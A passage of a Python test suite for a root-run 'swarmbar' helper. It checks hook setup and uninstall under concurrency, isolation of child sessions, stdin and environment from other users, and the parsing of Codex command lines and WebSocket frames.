            self.assertEqual(helper.refresh_hooks(relay), said[0] + ["hook sockets are still being set up"])
            ends(1)
            gates[2].set()
            # Each once, though two of them found it, and never again.
            with mock.patch.object(helper, "REFRESH_SECONDS", 10):
                self.assertEqual(helper.refresh_hooks(relay), ["no space in /home/b", "no space in /home/c"])
                gates[3].set()
                self.assertEqual(helper.refresh_hooks(relay), [])
        self.assertEqual(len(runs), 4)

    def hold_up(self, home):
        """Holds up every step of `home` until the gate opens, and fails it
        then as one that was stopped is. Returns (gate, begun)."""
        gate, begun, real = threading.Event(), threading.Event(), helper.spawn_step
        self.addCleanup(gate.set)

        def spawn(owner, kind, directory, child, *held):
            if directory.startswith(home + "/"):
                begun.set()
                gate.wait(20)
                raise OSError(110, "the step was stopped")
            return real(owner, kind, directory, child, *held)
        patch = mock.patch.object(helper, "spawn_step", spawn)
        patch.start()
        self.addCleanup(patch.stop)
        return gate, begun

    def test_the_home_that_is_waited_for_is_named(self):
        gate, begun = self.hold_up(self.a)
        relay = self.relay()
        with mock.patch.object(helper, "USER_STEP_SECONDS", 10):
            with mock.patch.object(helper, "REFRESH_SECONDS", 0.05):
                helper.refresh_hooks(relay)
                self.assertTrue(begun.wait(10))
                (waiting,) = helper.refresh_hooks(relay)
                self.assertIn("still being set up", waiting)
                self.assertIn(self.a, waiting)
            gate.set()
            with mock.patch.object(helper, "REFRESH_SECONDS", 10):
                self.assertEqual([w for w in helper.refresh_hooks(relay) if self.a not in w], [])
            self.assertEqual(list(relay.hubs), [self.b])

    def uninstall(self, relay):
        """helper.uninstall, kept off anything outside this test's homes."""
        with mock.patch.object(helper, "other_watchers", return_value=0), \
                mock.patch.object(helper, "remove_own_helper", return_value=(None, None)), \
                mock.patch.object(helper, "remove_sudoers_rule", return_value=("the rule", None)):
            return self.requests(relay, {"id": 1, "cmd": "uninstall"})[1]

    def test_a_host_is_cleaned_up_while_one_home_is_still_being_set_up(self):
        # The Mac stops watching whatever the answer is, so a refusal left
        # every home's files and the sudo rule behind for one home's step.
        gate, begun = self.hold_up(self.a)
        relay = self.relay()
        for home in self.homes:
            os.unlink(os.path.join(home, ".swarmbar", "swarmbar-remote-hook.sh"))
        open(os.path.join(self.b, ".swarmbar", "hook.lock"), "w").close()
        with mock.patch.object(helper, "hook_homes", return_value=self.homes), \
                mock.patch.object(helper, "USER_STEP_SECONDS", 10), \
                mock.patch.object(helper, "SETTLE_SECONDS", 0.1):
            helper.refresh_hooks(relay, 0)
            self.assertTrue(begun.wait(10))
            result = self.uninstall(relay)
            self.assertTrue(result["ok"], result)
            self.assertEqual(result["removed"], [self.b + "/.swarmbar", "the rule"])
            self.assertEqual([kept["path"] for kept in result["kept"]], [self.a + "/.swarmbar"])
            self.assertIn("still being set up", result["kept"][0]["reason"])
            # It goes on to no other home once it gets away.
            gate.set()
            self.assertTrue(helper.settle_refresh(relay, 10))
        self.assertEqual(relay.hubs, {})
        self.assertFalse(os.path.exists(self.b + "/.swarmbar"))

    def test_a_removal_waits_for_the_home_being_set_up(self):
        # In time it is cleaned up like any other, and what was still being
        # made there is not left behind the cleanup.
        relay, real, begun = self.relay(), helper.spawn_step, threading.Event()
        gate = threading.Event()
        self.addCleanup(gate.set)

        def spawn(owner, kind, directory, child, *held):
            if directory.startswith(self.a + "/") and kind == "bind" and not begun.is_set():
                begun.set()
                gate.wait(20)
            return real(owner, kind, directory, child, *held)
        for home in self.homes:
            os.unlink(os.path.join(home, ".swarmbar", "swarmbar-remote-hook.sh"))
        settle = helper.settle_refresh

        def settling(relay, seconds):
            gate.set()
            return settle(relay, seconds)
        with mock.patch.object(helper, "hook_homes", return_value=self.homes), \
                mock.patch.object(helper, "USER_STEP_SECONDS", 10), \
                mock.patch.object(helper, "spawn_step", spawn):
            helper.refresh_hooks(relay, 0)
            self.assertTrue(begun.wait(10))
            with mock.patch.object(helper, "settle_refresh", settling):
                result = self.uninstall(relay)
        self.assertEqual(result["kept"], [])
        self.assertEqual(result["removed"], [home + "/.swarmbar" for home in self.homes] + ["the rule"])
        self.assertEqual([os.path.exists(home + "/.swarmbar") for home in self.homes], [False, False])

    def test_no_thread_to_spare_is_an_error_like_any_other(self):
        # One root process serves every user, and what it cannot start for
        # one of them must read as that, never end a request or the helper.
        self.give_steps_time()
        relay, me = self.relay(), os.geteuid()
        left, right = socket.socketpair()
        self.addCleanup(left.close)
        self.addCleanup(right.close)
        before = open_descriptors()
        with mock.patch.object(helper.threading.Thread, "start",
                               side_effect=RuntimeError("can't start new thread")):
            with self.assertRaises(subprocess.SubprocessError):
                helper.run_command(["/bin/echo", "x"], user=me)
            with mock.patch.object(helper.os, "geteuid", return_value=0):
                with self.assertRaises(subprocess.SubprocessError):
                    helper.spawn_step(("a", 1500, 1500), "prepare", "/home/a/.swarmbar", right)
            self.assertIsNone(helper.look_for(1500, lambda: 1, 1))
            warnings = helper.refresh_hooks(relay)
            self.assertTrue([w for w in warnings if "thread" in w], warnings)
        self.assertEqual(open_descriptors(), before)
        # Nothing is left thinking one is still running.
        self.assertEqual(helper.look_for(1500, lambda: 1, 5), 1)
        self.assertEqual(helper.refresh_hooks(relay), [])
        self.assertEqual(sorted(relay.hubs), self.homes)

    def test_the_first_request_waits_for_no_home(self):
        gate = threading.Event()
        self.addCleanup(gate.set)
        out = EventSink()
        began = time.monotonic()
        with mock.patch.object(helper.HookRelay, "refresh", lambda relay: gate.wait(20) and [] or []), \
                mock.patch.object(helper, "_OUT", out), \
                mock.patch.object(helper, "REAP_SECONDS", 0.05):
            helper.main(io.StringIO('{"id": 1, "cmd": "ping"}\n'), out)
        self.assertEqual([event["id"] for event in out.events], [1])
        self.assertLess(time.monotonic() - began, 5)


# Runs the helper's children from a session that has a terminal, as a person
# running the setup command in one does, and reports what each could reach.
OPERATORS_TERMINAL = r"""
import fcntl, importlib.util, json, os, socket, sys, termios
helper_path, terminal, client = sys.argv[1:]
fcntl.ioctl(os.open(terminal, os.O_RDWR), termios.TIOCSCTTY, 0)
spec = importlib.util.spec_from_file_location("swarmbar_helper", helper_path)
helper = importlib.util.module_from_spec(spec)
spec.loader.exec_module(helper)
LOOK = '''
import json, os, socket, sys
def look():
    try:
        os.close(os.open("/dev/tty", os.O_RDWR))
        opened = True
    except OSError:
        opened = False
    return {"session": os.getsid(0), "pid": os.getpid(), "terminal": opened}
'''
exec(LOOK)
found = {"helper": look()}
helper.STEP_SOURCE = LOOK + '''
socket.socket(fileno=int(sys.argv[3])).sendall(json.dumps(look()).encode())
'''
parent, child = socket.socketpair()
step = helper.spawn_step(("me", os.geteuid(), os.getegid()), "prepare", "-", child)
child.close()
found["step"] = json.loads(parent.recv(65536).decode())
step.wait(10)
with open(client, "w") as handle:
    handle.write("#!" + sys.executable + " -I" + LOOK + "print(json.dumps(look()))")
os.chmod(client, 0o755)
helper.tmux_program = lambda uid: client
done = helper.tmux_command("/tmp/tmux-x/default", os.geteuid(), ["list-panes"])
found["tmux"] = json.loads(done.stdout.decode())
print(json.dumps(found))
"""


class ChildSessionTests(unittest.TestCase):
    """A process may open the terminal of the session it is in, whatever its
    uid, and type into it. So nothing the helper starts for another user may
    share the helper's session, which for the setup command is that of the
    person, often root, who ran it in a terminal."""

    def setUp(self):
        self.root = os.path.realpath(tempfile.mkdtemp(dir="/tmp", prefix="sbt-"))
        self.addCleanup(shutil.rmtree, self.root, True)
        self.client = os.path.join(self.root, "tmux")

    def tmux(self, script, timeout=5):
        """tmux_command, its client this shell script."""
        with open(self.client, "w") as handle:
            handle.write("#!/bin/sh\n" + script)
        os.chmod(self.client, 0o755)
        with mock.patch.object(helper, "tmux_program", lambda uid: self.client):
            return helper.tmux_command("/tmp/tmux-x/default", os.geteuid(), ["list-panes"],
                                       timeout=timeout)

    def test_no_child_can_reach_the_operators_terminal(self):
        import pty
        master, slave = pty.openpty()
        self.addCleanup(os.close, master)
        self.addCleanup(os.close, slave)
        done = subprocess.run(
            [sys.executable, "-I", "-B", "-c", OPERATORS_TERMINAL, helper.__file__,
             os.ttyname(slave), self.client],
            stdin=subprocess.DEVNULL, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
            start_new_session=True, timeout=60)
        self.assertEqual(done.returncode, 0, done.stderr.decode())
        found = json.loads(done.stdout.decode())
        # The helper itself has the terminal, so there is one to reach.
        self.assertTrue(found["helper"]["terminal"])
        for child in ("step", "tmux"):
            self.assertNotEqual(found[child]["session"], found["helper"]["session"], child)
            self.assertEqual(found[child]["session"], found[child]["pid"], child)
            self.assertFalse(found[child]["terminal"], child)

    def test_whatever_runs_as_another_user_gets_a_session_of_its_own(self):
        # Seen to at the one place children are started, so no caller can
        # leave it out.
        started = []

        class Recorded(subprocess.Popen):
            def __init__(self, argv, **options):
                started.append(options)
                raise OSError("recorded")
        left, right = socket.socketpair()
        self.addCleanup(left.close)
        self.addCleanup(right.close)
        entry = mock.Mock(pw_name="alice", pw_gid=1500)
        with mock.patch.object(subprocess, "Popen", Recorded), \
                mock.patch.object(helper.os, "geteuid", return_value=0), \
                mock.patch("pwd.getpwuid", return_value=entry), \
                mock.patch.object(helper, "supplementary_groups", return_value=[1500]), \
                mock.patch.object(helper, "tmux_program", lambda uid: "/usr/bin/tmux"):
            with self.assertRaises(OSError):
                helper.run_command(["/bin/echo"], user=1500, group=1500, extra_groups=[1500])
            with self.assertRaises(OSError):
                helper.spawn_step(("alice", 1500, 1500), "prepare", "/home/alice/.swarmbar", right)
            self.assertIsNone(helper.tmux_command("/tmp/tmux-1500/default", 1500, ["list-panes"]))
        self.assertEqual([options.get("user") for options in started], [1500] * 3)
        self.assertEqual([options.get("start_new_session") for options in started], [True] * 3)

    def test_a_tmux_client_in_its_own_session_keeps_its_bounds(self):
        # Its output limit and its time still hold, and its whole group goes
        # when either is passed, whatever it left holding the pipes.
        pidfile = os.path.join(self.root, "left")
        for tail in ("while :; do echo xxxxxxxxxxxxxxxx; done", "sleep 30"):
            began = time.monotonic()
            self.assertIsNone(self.tmux("sleep 30 &\necho $! > %s\n%s\n" % (pidfile, tail), timeout=2))
            self.assertLess(time.monotonic() - began, 10)
            with open(pidfile) as handle:
                left = handle.read().strip()

            def gone():
                state = subprocess.run(["ps", "-o", "stat=", "-p", left],
                                       stdout=subprocess.PIPE).stdout.strip()
                return not state or state.startswith(b"Z")
            self.assertTrue(wait_until(gone, 5), tail)

    def test_a_tmux_client_is_not_hunted_for_descendants(self):
        # What a server has its client start runs as the server's own user.
        # Looking for it would read every process of theirs on every call.
        with mock.patch.object(helper, "tmux_identity", return_value={"cwd": "/"}), \
                mock.patch.object(helper, "kill_marked", side_effect=AssertionError("hunted")):
            self.assertEqual(self.tmux("echo ok\n").stdout, b"ok\n")


class ChildStdinTests(unittest.TestCase):
    """The helper's stdin is the Mac's request stream, write_file contents
    and replies included. A tmux client hands its descriptors to its
    server, which may belong to any user, so no child may hold it."""

    def request_pipe(self):
        """Puts a pipe holding one request line on descriptor 0, as ssh
        does for a serving helper, and restores the real stdin after."""
        read_end, write_end = os.pipe()
        os.write(write_end, b'{"cmd":"write_file","content_b64":"c2VjcmV0"}\n')
        os.close(write_end)
        saved = os.dup(0)
        os.dup2(read_end, 0)
        os.close(read_end)

        def restore():
            os.dup2(saved, 0)
            os.close(saved)
        self.addCleanup(restore)

    def test_children_read_end_of_file_not_the_requests(self):
        for options in ({}, {"start_new_session": True},
                        {"start_new_session": True, "env": {"PATH": "/usr/bin:/bin"}}):
            self.request_pipe()
            done = helper.run_command(["/bin/sh", "-c", "cat"], timeout=5, **options)
            self.assertEqual(done.stdout, b"", options)
            # The request is still there for the helper to read.
            self.assertIn(b"write_file", os.read(0, 4096), options)

    def test_explicit_input_still_reaches_the_child(self):
        self.request_pipe()
        for options in ({}, {"start_new_session": True}):
            done = helper.run_command(["/bin/sh", "-c", "cat"], timeout=5, input=b"paste", **options)
            self.assertEqual(done.stdout, b"paste", options)

    def test_tmux_client_as_another_user_gets_only_what_it_needs(self):
        entry = mock.Mock(pw_name="alice", pw_gid=1500)
        seen = []

        def run(argv, timeout=5, input=None, **options):
            seen.append(options)
            return completed(argv, 0, "")
        environment = {"PATH": "/usr/bin:/bin", "LANG": "C.UTF-8", "LC_ALL": "C.UTF-8",
                       "SUDO_USER": "root-caller", "SBK_SECRET": "must not reach tmux"}
        with mock.patch.dict(os.environ, environment, clear=True), \
                mock.patch.object(helper.os, "geteuid", return_value=0), \
                mock.patch("pwd.getpwuid", return_value=entry), \
                mock.patch.object(helper, "supplementary_groups", return_value=[1500]), \
                mock.patch.object(helper, "tmux_program", lambda uid: "tmux"), \
                mock.patch.object(helper, "run_command", run):
            helper.tmux_command("/tmp/tmux-1500/default", 1500, ["list-panes"])
            helper.tmux_command("/tmp/tmux-0/default", 0, ["list-panes"])
        # The locale stays, so capture-pane keeps the selector's symbols.
        self.assertEqual(seen[0]["env"], {"PATH": "/usr/bin:/bin", "LANG": "C.UTF-8",
                                          "LC_ALL": "C.UTF-8"})
        # Root's own server gets the same: the rest of root's environment
        # came from the sudo caller.
        self.assertEqual(seen[1]["env"], seen[0]["env"])
        self.assertEqual(seen[1]["cwd"], "/")


# Codex's own server, which the helper answers a Codex request through. The
# exchange is a program of its own (CODEX_SOURCE) that runs in a child. Most
# of these call it here, against a scripted server on a real socket; the rest
# go through the request and the child, as the Mac does.
codex = type(helper)("swarmbar_codex")
exec(compile(helper.CODEX_SOURCE, "<swarmbar-codex>", "exec"), codex.__dict__)

CODEX_THREAD = "01a2b3c4-d5e6-7f80-9a1b-2c3d4e5f6071"
CODEX_OTHER_THREAD = "01a2b3c4-d5e6-7f80-9a1b-ffffffffffff"
CODEX_TURN = "01a2b3c4-d5e6-7f80-9a1b-000000000001"
CODEX_FOLDER = "/work/project"
# Takes its field out of the object it is put in.
ABSENT = object()


def codex_limits(**changes):
    return type("Limits", (codex.Limits,), changes)


# Long enough that a busy machine changes no outcome: every wait here ends as
# soon as the server says what is waited for.
PATIENT = codex_limits(seconds=25, appear=20, settle=0.05, confirm=20, running=20)
# For a server that never says it.
BRIEF = codex_limits(seconds=25, appear=0.1, settle=0.05, confirm=0.1, running=0.1)
# For a server that has stopped talking altogether.
SHORT = codex_limits(seconds=0.3, appear=0.1, settle=0.05, confirm=0.1, running=0.1, bytes=1 << 30)
# For a command that goes on after its approval is confirmed.
RUNNING = codex_limits(seconds=25, appear=20, settle=0.05, confirm=20, running=0.1)


def changed(base, changes):
    return dict((key, value) for key, value in dict(base, **changes).items() if value is not ABSENT)


# What the real server says, in the words of 0.179.

def codex_session(status, **more):
    return {"result": {"readState": None, "thread": changed({
        "id": CODEX_THREAD, "parentThreadId": None, "ephemeral": False, "source": "vscode",
        "status": status, "turns": []}, more)}}


CODEX_WAITING = codex_session({"type": "active", "activeFlags": ["waitingOnApproval"]})
CODEX_IDLE = codex_session({"type": "idle"})


def codex_asks(number=7, method="item/commandExecution/requestApproval", **changes):
    return {"method": method, "id": number, "params": changed({
        "kind": "command", "threadId": CODEX_THREAD, "turnId": CODEX_TURN, "itemId": "call_1",
        "startedAtMs": 1, "environmentId": "local", "reason": "Do you want to let this run?",
        "command": "/bin/bash -lc 'echo hi'", "cwd": CODEX_FOLDER,
        "commandActions": [{"type": "unknown", "command": "echo hi"}],
        "proposedExecpolicyAmendment": ["echo", "hi"],
        "availableDecisions": ["accept", {"acceptWithExecpolicyAmendment": {
            "execpolicy_amendment": ["echo", "hi"]}}, "cancel"]}, changes)}


def codex_resolved(number=7):
    return {"method": "serverRequest/resolved", "params": {"threadId": CODEX_THREAD, "requestId": number}}


def codex_ended(status, exit=0, item="call_1", thread=CODEX_THREAD):
    return {"method": "item/completed", "params": {"threadId": thread, "item": {
        "type": "commandExecution", "id": item, "status": status, "exitCode": exit}}}


def codex_turn_ended(status, thread=CODEX_THREAD):
    return {"method": "turn/completed", "params": {
        "threadId": thread, "turn": {"id": CODEX_TURN, "status": status}}}


def codex_error(message, **more):
    return {"error": dict({"code": -32600, "message": message}, **more)}


def server_frame(code, payload, last=True, reserved=0, masked=False):
    """A frame as a server writes it, or as one should not."""
    size, bit = len(payload), 0x80 if masked else 0
    head = bytes([(0x80 if last else 0) | reserved | code])
    if size < 126:
        head += bytes([bit | size])
    elif size < 65536:
        head += bytes([bit | 126]) + size.to_bytes(2, "big")
    else:
        head += bytes([bit | 127]) + size.to_bytes(8, "big")
    return head + (b"\0\0\0\0" if masked else b"") + payload


class CodexLayout(object):
    """A home and the folder its Codex server's socket goes in, laid out as
    Codex lays them out, under a short folder of the test's own: a socket's
    path may hold 103 bytes, and its name alone is 64. `older` is as Codex did
    it before 0.156, with the socket in the home itself."""

    def __init__(self, base=None, home="home", older=False):
        while base is None:
            # Stands in for /tmp.
            base = os.path.join(os.path.realpath("/tmp"), "s" + os.urandom(3).hex())
            try:
                os.mkdir(base, 0o700)
                # Also for a test that fails before it has tidied up.
                atexit.register(shutil.rmtree, base, True)
            except FileExistsError:
                base = None
        self.base = base
        self.home = os.path.join(base, home)
        self.codex_home = self.home + "/.codex"
        self.control = self.codex_home + "/app-server-control"
        self.link = self.control + "/app-server-control.sock"
        self.folder = "%s/codex-daemon-%d" % (base, os.geteuid())
        self.socket = self.folder + "/" + hashlib.sha256(self.link.encode("utf-8")).hexdigest()
        os.makedirs(self.control, 0o700)
        if older:
            self.socket = self.link
            return
        os.makedirs(self.folder, 0o700, exist_ok=True)
        os.symlink(self.socket, self.link)

    def listen(self, path=None):
        """A socket there that listens."""
        listener = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        listener.bind(path or self.socket)
        os.chmod(path or self.socket, 0o600)
        listener.listen(8)
        return listener

    def relink(self, target):
        os.unlink(self.link)
        os.symlink(target, self.link)

    def remove(self):
        shutil.rmtree(self.base, ignore_errors=True)


class Gone(Exception):
    """The client is gone, or the script has said all it will."""


class CodexVisitor(object):
    """The server's end of its one connection."""

    def __init__(self, sock, server):
        self.sock, self.server = sock, server
        self.buffer, self.upgraded, self.open = b"", False, True
        # Bytes left to say. Spent, the server falls silent and only
        # listens, or hangs up.
        self.budget, self.hangs_up_when_spent = None, False

    def hang_up(self):
        self.open = False
        self.sock.close()

    def listen_to_the_end(self):
        while True:
            self.read() if self.upgraded else self.take(1)

    def write(self, data):
        allowed = data if self.budget is None else data[:self.budget]
        if self.budget is not None:
            self.budget -= len(allowed)
        if not self.open:
            raise Gone()
        try:
            self.sock.sendall(allowed)
        except OSError:
            self.server.left = True
            raise Gone()
        self.server.sent += len(allowed)
        if len(allowed) < len(data):
            if self.hangs_up_when_spent:
                self.hang_up()
            else:
                self.listen_to_the_end()
            raise Gone()

    def send(self, *messages):
        """Messages, all in one write."""
        self.write(b"".join(server_frame(1, json.dumps(message).encode("utf-8")) for message in messages))

    def take(self, count):
        while len(self.buffer) < count:
            if not self.open:
                raise Gone()
            try:
                data = self.sock.recv(65536)
            except OSError:
                data = b""
            if not data:
                self.server.left = True
                raise Gone()
            self.buffer += data
        out, self.buffer = self.buffer[:count], self.buffer[count:]
        return out

    def read(self):
        """The client's next message. Pongs are counted on the way."""
        while True:
            code, size = self.take(2)
            size &= 127
            if size > 125:
                size = int.from_bytes(self.take(2 if size == 126 else 8), "big")
            mask = self.take(4)
            body = bytes(byte ^ mask[at % 4] for at, byte in enumerate(self.take(size)))
            if code == 0x81:
                self.server.messages.append(body.decode("utf-8"))
                return json.loads(self.server.messages[-1])
            if code == 0x8A:
                self.server.pongs += 1
            elif code == 0x88:
                self.server.goodbyes += 1
            else:
                self.server.messages.append("frame %d" % code)

    def upgrade(self, proof=None):
        head = b""
        while not head.endswith(b"\r\n\r\n"):
            head += self.take(1)
        key = re.search(rb"\r\nSec-WebSocket-Key: (\S+)\r\n", head).group(1)
        proof = proof or base64.b64encode(hashlib.sha1(key + b"258EAFA5-E914-47DA-95CA-C5AB0DC85B11").digest())
        self.write(b"HTTP/1.1 101 Switching Protocols\r\nconnection: Upgrade\r\nupgrade: websocket\r\n"
                   b"sec-websocket-accept: " + proof + b"\r\n"
                   b"x-codex-websocket-max-unfragmented-message-bytes: 16777216\r\n\r\n")
        self.upgraded = True

    def serve(self, home=None, reads=(CODEX_WAITING,), resume=None, asks=None, late=(),
              before_hello=None, resumed=None, answered=None, proof=None):
        """The part of the real server that one answer uses. Left alone, it
        goes as there. `reads` is what each thread/read is told, the last one
        from then on, and `late` is sent in the same breath as the reply to
        the read after the session was resumed."""
        self.upgrade(proof)
        reads, joined = list(reads), False
        while True:
            sent = self.read()
            method = sent.get("method")
            if method == "initialize":
                if before_hello:
                    before_hello(self)
                self.send({"id": sent["id"], "result": {
                    "userAgent": "codex-tui/0.0.0", "codexHome": home or self.server.layout.codex_home,
                    "platformFamily": "unix", "platformOs": "linux"}})
            elif method == "thread/read":
                reply = reads.pop(0) if len(reads) > 1 else reads[0]
                self.send(dict(reply, id=sent["id"]), *(late if joined else ()))
            elif method == "thread/resume":
                joined = True
                self.send(dict(resume or {"result": {"thread": {"id": CODEX_THREAD}, "model": "m"}},
                               id=sent["id"]), *([codex_asks()] if asks is None else asks))
                if resumed:
                    resumed(self)
            elif method is None:
                if answered:
                    answered(self)
                else:
                    self.send(codex_resolved(), codex_ended("completed"))


class FakeCodex(object):
    """A stand-in for Codex's background server, on a real socket, following a
    script with the one client that connects and keeping what it sent."""

    def __init__(self, script=None, layout=None):
        self.layout = layout or CodexLayout()
        self.script = script or (lambda visitor: visitor.serve())
        # What the client did: every message it sent, as text, and whether it
        # closed its end.
        self.connected, self.messages, self.pongs, self.goodbyes = False, [], 0, 0
        self.left, self.sent, self.error = False, 0, None
        self.listener = self.layout.listen()
        self.listener.settimeout(0.02)
        self.stopping = threading.Event()
        self.thread = threading.Thread(target=self.run)
        self.thread.daemon = True
        self.thread.start()

    def run(self):
        while not self.connected:
            # Asked before looking: a client that came and went is still in
            # the queue.
            last = self.stopping.is_set()
            try:
                sock, _ = self.listener.accept()
                self.connected = True
            except socket.timeout:
                if last:
                    return
        sock.settimeout(None)
        visitor = CodexVisitor(sock, self)
        try:
            self.script(visitor)
            visitor.listen_to_the_end()
        except Gone:
            pass
        except Exception as error:
            self.error = error
        visitor.hang_up()

    @property
    def answers(self):
        """The messages that are no call or notice of the client's own: its
        answers to requests, whichever request they name."""
        return [each for each in self.messages if '"method"' not in each]

    def finish(self):
        """Ends the server, and leaves what its client did to be looked at."""
        self.stopping.set()
        self.thread.join(30)
        alive = self.thread.is_alive()
        self.listener.close()
        self.layout.remove()
        if alive:
            raise AssertionError("the client never left")
        if self.error is not None:
            raise self.error
        return self


def codex_answered(decision="accept", number=7):
    return '{"id":%s,"result":{"decision":"%s"}}' % (number, decision)


class CodexShellLineTests(unittest.TestCase):
    """Codex joins a command's argument list into one shell line. What a
    person was shown is only the last word of it, so the line has to come
    apart exactly, or not at all."""

    def test_the_command_comes_out_exactly(self):
        for line, expected in (
                ("/bin/zsh -lc 'echo hi'", "echo hi"),
                ("/bin/bash -lc ls", "ls"),
                ("/bin/sh -c 'echo hi'", "echo hi"),
                ("/usr/bin/bash -lc \"it's\"", "it's"),
                ("/bin/zsh -lc 'a'\"'\"'b'", "a'b"),
                ("/bin/zsh -lc ''", ""),
                ("/bin/zsh -lc '   '", "   "),
                ("/bin/zsh -lc \"say \\\"\\$HOME\\\" \\\\ \\`x\\`\"", "say \"$HOME\" \\ `x`"),
                ("/bin/zsh -lc \"a\\b\"", "a\\b"),
                ("/bin/zsh -lc 'cat <<EOF\nfirst\n\n\tthird\nEOF'", "cat <<EOF\nfirst\n\n\tthird\nEOF"),
                ("/bin/zsh -lc 'echo one\r\necho two\r\n'", "echo one\r\necho two\r\n"),
                ("/bin/zsh -lc 'echo caf\u00e9 \u6f22\u5b57'", "echo caf\u00e9 \u6f22\u5b57"),
                ("/bin/zsh -lc 'echo a # note'", "echo a # note")):
            self.assertEqual(codex.script_of(line), expected, line)

    def test_anything_else_is_not_read(self):
        for line in ("/usr/bin/python3 -c 'echo hi'", "/private/tmp/work/bash -lc 'echo hi'",
                     "/opt/tools/bin/zsh -lc 'echo hi'", "zsh -lc 'echo hi'", "/bin/zsh -lc 'echo hi' rm",
                     "/bin/zsh -lc", "/bin/zsh -ic 'echo hi'", "/bin/zsh 'echo hi'", "/bin/zsh -lc 'echo hi",
                     "/bin/zsh -lc \"echo hi", "/bin/zsh -lc \"echo hi\\", "/bin/zsh -lc echo\\",
                     "<command included NUL byte>", "echo hi", "", None, 7, ["/bin/zsh", "-lc", "echo hi"]):
            self.assertIsNone(codex.script_of(line), line)

    def test_every_quoting_comes_apart(self):
        # Any argument list, quoted any way a shell allows, comes back as it
        # went in.
        dice = random.Random(20261223)
        letters = "abc XYZ019-_/.=:'\"\\$`&|;(){}[]<>*?~#%!^,\t\n\r\u00e9\u0301\u037e\u212a\u6f22\U0001f680"
        plain = set("abcXYZ019-_/.=:,%\r\u00e9\u0301\u037e\u212a\u6f22\U0001f680")

        def quoted(word):
            """One word, each stretch of it quoted in a way picked at random."""
            if not word:
                return dice.choice(["''", '""'])
            out = ""
            while word:
                count = dice.randint(1, 4)
                piece, word = word[:count], word[count:]
                way = dice.randrange(4)
                if way == 0 and plain.issuperset(piece):
                    out += piece
                elif way == 1 and "'" not in piece:
                    out += "'" + piece + "'"
                elif way == 2 and "\n" not in piece:
                    out += "".join("\\" + letter for letter in piece)
                else:
                    out += '"' + re.sub(r'([$`"\\])', r"\\\1", piece) + '"'
            return out
        for _ in range(3000):
            argv = ["".join(dice.choice(letters) for _ in range(dice.randint(0, 12)))
                    for _ in range(dice.randint(1, 5))]
            line = " ".join(quoted(word) for word in argv)
            self.assertEqual(codex.words(line), argv, line)

    def test_a_very_long_command_is_split_in_one_pass(self):
        # The length of a command is the model's to choose. A splitter that
        # copied its word for every byte would take hours over this one.
        size = 3 << 20
        began = time.monotonic()
        for text in ("a" * size, "\\a" * (size // 2), "''" * (size // 2) + "a"):
            self.assertIsNotNone(codex.script_of("/bin/zsh -lc " + text))
            self.assertIsNotNone(codex.script_of('/bin/zsh -lc "' + text.replace("'", " ") + '"'))
        self.assertLess(time.monotonic() - began, 60)


class CodexFramesTests(unittest.TestCase):
    """The little of WebSocket the server needs."""

    def events(self, data, limit=1 << 20, piece=1 << 30):
        frames, out = codex.Frames(limit), []
        for at in range(0, len(data), piece):
            frames.append(data[at:at + piece])
            event = frames.next()
            while event is not None:
                out.append((event[0], bytes(event[1])))
                event = frames.next()
        return out

    def test_messages_survive_any_split(self):
        # However the bytes arrive, the same messages come out.
        bodies = [bytes(at % 251 for at in range(size)) for size in (0, 1, 125, 126, 127, 65535, 65536)]
        data = b"".join(server_frame(1, body) for body in bodies)
        for piece in (1, 2, 3, 7, 4096, 1 << 30):
            self.assertEqual(self.events(data, piece=piece), [(1, body) for body in bodies], piece)

    def test_a_message_in_pieces_is_one_message(self):
        data = (server_frame(9, b"one") + server_frame(1, b"ab", last=False) + server_frame(9, b"two")
                + server_frame(0, b"cd", last=False) + server_frame(10, b"") + server_frame(0, b"ef")
                + server_frame(1, b"", last=False) + server_frame(0, b"g") + server_frame(8, b"\x03\xe8"))
        for piece in (1, 5, 1 << 30):
            self.assertEqual(self.events(data, piece=piece), [
                (9, b"one"), (9, b"two"), (1, b"abcdef"), (1, b"g"), (8, b"\x03\xe8")])

    def test_frames_the_server_would_not_send_stop_it(self):
        for name, data in (
                ("masked", server_frame(1, b"{}", masked=True)),
                ("a reserved bit", server_frame(1, b"{}", reserved=0x40)),
                ("binary", server_frame(2, b"{}")),
                ("a code nobody uses", server_frame(3, b"")),
                ("a control code nobody uses", server_frame(11, b"")),
                ("a continuation of nothing", server_frame(0, b"{")),
                ("text inside an unfinished text", server_frame(1, b"{", last=False) + server_frame(1, b"}")),
                ("a ping in pieces", server_frame(9, b"", last=False)),
                ("a long ping", server_frame(9, bytes(126)))):
            for piece in (1, 1 << 30):
                with self.assertRaises(codex.Stop, msg=name) as raised:
                    self.events(data, piece=piece)
                self.assertEqual(raised.exception.reason, "unclear")

    def test_a_message_too_large_is_refused_from_its_header(self):
        # The announced size is judged, not waited for or made room for.
        for size in (1 << 40, 1 << 63, (1 << 64) - 1, 101):
            with self.assertRaises(codex.Stop, msg=size):
                self.events(b"\x81\x7f" + size.to_bytes(8, "big"), limit=100)
        # The limit is on the message, however many pieces it comes in.
        with self.assertRaises(codex.Stop):
            self.events(server_frame(1, b" " * 60, last=False) + server_frame(0, b" " * 60), limit=100)

    def test_what_is_sent_is_masked(self):
        # A client must mask what it sends, and the three size forms are read
        # back by the far side.
        for size in (0, 1, 125, 126, 65535, 65536):
            body = bytes(at * 7 % 256 for at in range(size))
            sent = codex.masked(1, body)
            self.assertEqual(sent[0], 0x81)
            self.assertTrue(sent[1] & 0x80)
            head = 2 if size < 126 else 4 if size < 65536 else 10
            if head > 2:
                self.assertEqual(int.from_bytes(sent[2:head], "big"), size)
            self.assertEqual(len(sent), head + 4 + size)
            mask = sent[head:head + 4]
            self.assertEqual(bytes(byte ^ mask[at % 4] for at, byte in enumerate(sent[head + 4:])), body)

    def test_only_a_proven_upgrade_counts(self):
        # The key and proof are the protocol's own published example.
        key, proof = "dGhlIHNhbXBsZSBub25jZQ==", "s3pPLMBiTxaQ9kYGzzhZRbK+xOo="
        for head, expected in (
                ("HTTP/1.1 101 Switching Protocols\r\nconnection: Upgrade\r\nsec-websocket-accept: " + proof, True),
                ("HTTP/1.1 101 Switching Protocols\r\nSec-WebSocket-Accept:%s\r\nx-other: 1" % proof, True),
                ("HTTP/1.1 200 OK\r\nsec-websocket-accept: " + proof, False),
                ("HTTP/1.1 1010 Odd\r\nsec-websocket-accept: " + proof, False),
                ("HTTP/1.0 101 Switching Protocols\r\nsec-websocket-accept: " + proof, False),
